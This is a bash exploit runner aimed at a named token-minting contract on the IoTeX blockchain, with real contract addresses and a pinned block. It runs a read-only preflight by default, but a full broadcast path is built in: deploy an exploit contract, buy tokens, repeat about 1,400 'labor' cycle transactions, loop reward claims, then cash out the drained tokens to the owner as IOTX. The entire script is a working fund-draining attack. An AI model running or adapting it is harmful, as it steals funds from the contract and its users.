#!/usr/bin/env bash
# EX-327 StarCrazy AlianaMinting v1 labor-drain exploit — IoTeX (chain id 4689)
# DEFAULT = DRY-RUN preflight simulation only (no signing/broadcast).
# Broadcast requires: --broadcast AND CONFIRM_BROADCAST=YES_BROADCAST_EX327 AND PRIVATE_KEY.
# FULL=1 (optional) executes the full staged sequence (deploy, buy, deposit, cycles, claims, exit).
set -euo pipefail
cd "$(dirname "$0")"
MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true; fi
: "${RPC_URL:?ABORT: export RPC_URL for IoTeX (chain id 4689)}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "4689" ]] || { echo "ABORT: chain id $CHAIN_ID != 4689"; exit 2; }
PIN_BLOCK="${FORK_BLOCK:-55993125}"
RPC_BLOCK="$(cast block-number --rpc-url "$RPC_URL")"
# allow historical pin within public RPC retention or closer head
SALE=0xCf5868F75c5d693a60Be343DDab4deD0eEBDBFc7
MINT=0xdAE9c3b046171c0f5f8B295655b1bcB92C245938
GFT=0x17Df9fBFC1CdAB0f90eDDC318C4f6FcADA730cf2
TOTAL="$(cast call "$SALE" 'totalSale()(uint256)' --rpc-url "$RPC_URL" --block "$PIN_BLOCK" 2>/dev/null | awk '{print $1}' || true)"
LABOR="$(cast call "$MINT" 'labor()(uint256)' --rpc-url "$RPC_URL" --block "$PIN_BLOCK" 2>/dev/null | awk '{print $1}' || true)"
BAL="$(cast call "$GFT" 'balanceOf(address)(uint256)' "$MINT" --rpc-url "$RPC_URL" --block "$PIN_BLOCK" 2>/dev/null | awk '{print $1}' || true)"
[[ -n "$BAL" && "$BAL" != "0" ]] || { echo "ABORT: no live state at block $PIN_BLOCK"; exit 2; }
echo "Preflight OK: chain=4689 block=$PIN_BLOCK totalSale=$TOTAL labor=$LABOR v1GFT=$BAL"

if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX327" ]] || { echo "ABORT: requires CONFIRM_BROADCAST=YES_BROADCAST_EX327"; exit 2; }
  [[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: export PRIVATE_KEY in env (never in files)"; exit 2; }
  if [[ "${FULL:-0}" != "1" ]]; then
    echo "BROADCAST stage STAGE=${STAGE:-deploy}"
    forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -vvvv
    exit 0
  fi
  : "${EXPLOIT_ADDRESS:?ABORT: set EXPLOIT_ADDRESS after deploy, or deploy first with STAGE=deploy}"
  echo "FULL BROADCAST sequence; ensure 17,000+ IOTX/17,937 GFT funding. Stage deploy must have been done first."
  # Stage 1 buy: send 17,000 IOTX (wrapped into WIOTX; router buys exact 17,937 GFT; remainder stays in master)
  STAGE=buy FUND_WEI=17000000000000000000000 forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -vvvv
  # Stage 2 deposit A
  STAGE=deposit forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -vvvv
  # Stage 3 cycles: main 8,436 x LP17982 token 6685970, outer 6745456, batches of 6 = 1,406 txs
  for i in $(seq 1 1406); do
    STAGE=cycles INNER_ID=6685970 OUTER_ID=6745456 CYCLE_COUNT=6 forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -qq
  done
  # fine tune: 27 x LP585 token 6746208 (6+6+6+6+3)
  for c in 6 6 6 6 3; do STAGE=cycles INNER_ID=6746208 OUTER_ID=6745456 CYCLE_COUNT=$c forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -qq; done
  # fine tune: 8 x LP427 token 6748118 (6+2)
  for c in 6 2; do STAGE=cycles INNER_ID=6748118 OUTER_ID=6745456 CYCLE_COUNT=$c forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -qq; done
  # fine tune: 5 x LP915 token 6746209
  STAGE=cycles INNER_ID=6746209 OUTER_ID=6745456 CYCLE_COUNT=5 forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -qq
  # Stage 4 claims: one tx per block; stop when exhausted (expected 238 successful claims; 300 attempts max)
  for i in $(seq 1 300); do
    if ! STAGE=claim forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -qq; then echo "claim loop stopped at $i"; break; fi
  done
  # Stage 5 exit all GFT -> WIOTX -> native IOTX to owner
  STAGE=exit forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --broadcast --slow -vvvv
else
  [[ "$TOTAL" == "27" && "$LABOR" == "151579709" && "$BAL" == "489083137598426215107622" ]] || { echo "ABORT: pinned state differs at block $PIN_BLOCK (expected totalSale=27, labor=151579709, v1GFT=489083137598426215107622)"; exit 2; }
  echo "DRY-RUN: pin=$PIN_BLOCK; read-only preflight/simulation only (no signing/broadcast)."
  PREFLIGHT_LABOR="$LABOR" PREFLIGHT_TOTAL_SALE="$TOTAL" PREFLIGHT_V1_GFT="$BAL" PREFLIGHT_PRICE_SUM=17937000000000000000000 STAGE=preflight forge script script/Execute.s.sol:Execute -vv
fi
